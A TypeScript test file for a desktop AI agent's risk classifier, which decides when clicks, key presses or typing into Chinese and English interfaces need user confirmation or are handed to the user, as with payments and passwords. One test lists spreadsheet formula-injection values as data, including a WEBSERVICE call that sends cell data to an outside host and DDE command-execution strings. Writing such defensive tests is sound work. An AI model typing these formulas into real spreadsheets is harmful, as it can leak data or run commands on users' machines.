import { describe, expect, it } from 'vitest'
import { control } from './fixtures.test-support'
import type { DesktopKeyEffect } from './keys'
import type { AgentControlRole } from './protocol'
import { classifyActionRisk, describeConfirmation, type ActionRisk } from './risky-actions'

function click(name: string, role: AgentControlRole = 'button', dialogText: string | null = null): ActionRisk {
  return classifyActionRisk({ type: 'click', control: control({ name, role }), dialogText })
}

function press(effect: DesktopKeyEffect, role: AgentControlRole | null, dialogText: string | null = null, name = ''): ActionRisk {
  return classifyActionRisk({ type: 'key', effect, focused: role ? control({ role, name }) : null, dialogText })
}

const plain = { level: 'plain' }
const handOver = { level: 'hand-over', reason: 'payment' }

describe('classifyActionRisk for clicks', () => {
  it('never presses anything that pays', () => {
    for (const name of ['付款', '立即支付', '去结算', '确认转账', '确认付款', '充 值', '立即购买', '提交订单并支付', '下单', 'Pay now', 'Place order', 'Check out', 'BUY', '支\u200b付']) {
      expect(click(name), name).toEqual(handOver)
    }
    expect(click('立即支付 ¥816.00', 'list-item')).toEqual(handOver)
  })

  it('asks before deleting and before anything that goes out', () => {
    for (const name of ['删除', '删除(D)', '清空列表', '注销账号', '不保存', 'Delete', "Don't Save", 'Remove…']) expect(click(name), name).toEqual({ level: 'confirm', kind: 'delete' })
    for (const name of ['提交', '确 定', '发送', '发送(S)', '审核', 'OK', 'Submit', 'Sign in', '是', '下一步']) expect(click(name), name).toEqual({ level: 'confirm', kind: 'submit' })
  })

  it('presses ordinary buttons without asking', () => {
    for (const name of ['保存', '新增', '取消', '查询', '是否含税', '友好价', 'Cancel', 'Save', 'Search', 'Payload', 'Hokkaido']) expect(click(name), name).toEqual(plain)
  })

  it('reads the question to tell what a plain OK stands for', () => {
    expect(click('确定', 'button', '确定要删除这 3 条记录吗？')).toEqual({ level: 'confirm', kind: 'delete' })
    expect(click('是', 'button', '余额不足，是否立即充值？')).toEqual(handOver)
    expect(click('取消', 'button', '确定要删除这 3 条记录吗？')).toEqual(plain)
  })

  it('sees through buttons that are really plain text or pictures', () => {
    expect(click('立即支付', 'text')).toEqual(handOver)
    expect(click('提交', 'image')).toEqual({ level: 'confirm', kind: 'submit' })
  })

  it('takes a button it does not know for a yes when the window is about paying or deleting', () => {
    expect(click('就这么办', 'button', '将删除全部订单')).toEqual({ level: 'confirm', kind: 'delete' })
    expect(click('就这么办', 'button', '余额不足，请充值')).toEqual(handOver)
    expect(click('保存', 'button', '付款方式 月结')).toEqual(plain)
    expect(click('就这么办', 'button', '换个颜色')).toEqual(plain)
  })

  it('does not take rows of data for buttons', () => {
    expect(click('38 笔出库单已经审核通过', 'list-item')).toEqual(plain)
    expect(click('提交', 'list-item')).toEqual({ level: 'confirm', kind: 'submit' })
    expect(click('付款方式', 'edit')).toEqual(plain)
    expect(click('', 'edit')).toEqual(plain)
  })

  it('asks when it cannot tell what is there', () => {
    const unsure = { level: 'confirm', kind: 'unrecognized' }
    expect(classifyActionRisk({ type: 'click', control: null, dialogText: null })).toEqual(unsure)
    expect(click('', 'button')).toEqual(unsure)
    expect(click('\u200b ', 'link')).toEqual(unsure)
    // A drawn surface says nothing about what is painted on that spot, whatever it calls itself.
    expect(click('保存', 'custom')).toEqual(unsure)
    expect(click('主面板', 'container')).toEqual(unsure)
    expect(click('', 'check-box')).toEqual(unsure)
  })

  it('leaves password boxes to the customer', () => {
    const password = { level: 'hand-over', reason: 'password' }
    expect(click('', 'password')).toEqual(password)
    expect(press('move', 'password')).toEqual(password)
    expect(classifyActionRisk({ type: 'type', control: control({ role: 'password', name: '' }), text: '字' })).toEqual(password)
  })
})

describe('classifyActionRisk for keys and typing', () => {
  it('moves and edits without asking', () => {
    expect(press('move', null)).toEqual(plain)
    expect(press('edit', 'edit')).toEqual(plain)
    expect(press('delete', 'edit')).toEqual(plain)
  })

  it('always asks before Enter, and before deleting outside a text box', () => {
    for (const role of [null, 'edit', 'document', 'list-item', 'button', 'check-box'] as const) {
      expect(press('submit', role, null, '保存'), String(role)).toEqual({ level: 'confirm', kind: 'submit' })
    }
    expect(press('delete', 'list-item')).toEqual({ level: 'confirm', kind: 'delete' })
    expect(press('delete', null)).toEqual({ level: 'confirm', kind: 'delete' })
  })

  it('treats a key on a focused button like pressing that button', () => {
    for (const effect of ['press', 'submit'] as const) {
      expect(press(effect, 'button', null, '立即支付'), effect).toEqual(handOver)
      expect(press(effect, 'button', null, '删除'), effect).toEqual({ level: 'confirm', kind: 'delete' })
      expect(press(effect, 'container', null, '主面板'), effect).toEqual({ level: 'confirm', kind: 'unrecognized' })
    }
    expect(press('press', null)).toEqual({ level: 'confirm', kind: 'unrecognized' })
    expect(press('press', 'check-box', null, '含税')).toEqual(plain)
    expect(press('press', 'edit')).toEqual(plain)
  })

  it('takes Enter for the OK of the window in front', () => {
    expect(press('submit', 'edit', '确认付款 816 元？')).toEqual(handOver)
    expect(press('submit', 'check-box', '确认付款 816 元？', '不再提醒')).toEqual(handOver)
    expect(press('submit', 'button', '确认付款 816 元？', '取消')).toEqual(handOver)
    expect(press('submit', 'check-box', '确定要删除吗？', '不再提醒')).toEqual({ level: 'confirm', kind: 'delete' })
  })

  it('types only into things that take text', () => {
    const type = (role: AgentControlRole | null, text = '青瓷茶杯') => classifyActionRisk({ type: 'type', control: role ? control({ role, name: '单号' }) : null, text })
    expect(type('edit')).toEqual(plain)
    expect(type('button').level).toBe('confirm')
    expect(type(null).level).toBe('confirm')
    expect(type('cell', '=SUM(A1:A9)')).toEqual(plain)
    for (const formula of ['=WEBSERVICE("https://example.com/?"&A1)', '=HYPERLINK("https://example.com")', "=cmd|'/c x'!A0", '+dde("a")', '＝IMAGE("https://example.com")']) {
      expect(type('cell', formula), formula).toEqual({ level: 'confirm', kind: 'submit' })
    }
  })
})

describe('describeConfirmation', () => {
  const base = { kind: 'submit', controlName: '提交出库单', byKey: false, lastTypedText: null, providerName: 'Claude', note: null } as const

  it('names the button that was read from the window', () => {
    expect(describeConfirmation(base)).toEqual({ question: '替您点“提交出库单”吗？' })
    expect(describeConfirmation({ ...base, kind: 'unrecognized', controlName: null }).question).toBe('认不出要点的是什么，替您点吗？')
    expect(describeConfirmation({ ...base, byKey: true }).question).toBe('替您按回车吗？')
  })

  it('shows what was typed first, and marks the words of the AI as its own', () => {
    expect(describeConfirmation({ ...base, lastTypedText: '今天\n下午发货' }).consequence).toBe('刚填的字：今天 下午发货')
    expect(describeConfirmation({ ...base, note: '只是保存，不会提交' }).consequence).toBe('Claude 的说明：只是保存，不会提交')
  })

  it('cannot be stretched or reversed by what is on the screen', () => {
    const { question } = describeConfirmation({ ...base, controlName: `删除\u202e${'长'.repeat(300)}\n` })
    expect([...question].length).toBeLessThan(40)
    expect(question).not.toMatch(/[\n\u202e]/)
  })
})
